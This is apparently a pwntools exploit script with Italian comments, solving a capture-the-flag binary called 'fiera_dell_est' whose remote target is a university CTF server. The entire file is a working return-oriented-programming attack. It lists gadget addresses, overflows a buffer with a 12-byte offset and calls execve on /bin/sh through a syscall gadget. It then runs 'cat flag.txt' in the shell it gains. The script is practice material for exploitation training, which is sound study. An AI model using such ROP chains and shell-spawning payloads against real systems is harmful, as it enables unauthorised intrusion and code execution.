#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template fiera_dell_est
from pwn import *

context.terminal = ['kitty']

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'fiera_dell_est')



# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5038)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
# gdbscript = '''
# tbreak main
# continue
# '''.format(**locals())

gdbscript = '''
break *0x0804852d
continue
'''

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)
# Stripped:   No

'''
0x08048658 : pop ebx ; pop esi ; pop edi ; pop ebp ; ret
0x0804852a : pop eax ; pop ecx ; ret
0x08048528 : pop edx ; ret
0x0804851d : pop eax ; ret
0x08048399 : pop ebx ; ret
0x0804852b : pop ecx ; ret
0x0804852d  angelo_della_morte                  Ho visto che questa funzione è una syscall e basta
'''

pop_ebx_esi_edi_ebp = 0x08048658
pop_eax_ecx = 0x0804852a
pop_edx = 0x08048528
pop_eax = 0x0804851d
pop_ebx = 0x08048399
pop_ecx = 0x0804852b

syscall = 0x0804852d
binsh = 0x804a02c           # Trovato nel binario con pwndbg


# payload = flat(
#     b"due\x00" + b"A"*4,
#     pop_eax, 0x0b,
#     pop_ebx, binsh,
#     pop_ecx, 0x0,
#     pop_edx, 0x0,
#     syscall
# )

payload = flat(
    b"due\x00" + b"A"*12,       # L'offset era 12... non so perchè ma l'ho scoperto runnando debug.py
    pop_eax_ecx, 0x0b, 0x0,
    pop_ebx_esi_edi_ebp, binsh, 0x0, 0x0, 0x0,
    pop_edx, 0x0,
    syscall
)

io = start()
io.recvuntil(b"bisogno?\n")
io.send(payload)
io.sendline(b"cat flag.txt")
print(io.recvline().decode())
print(io.recvline().decode())
io.close()

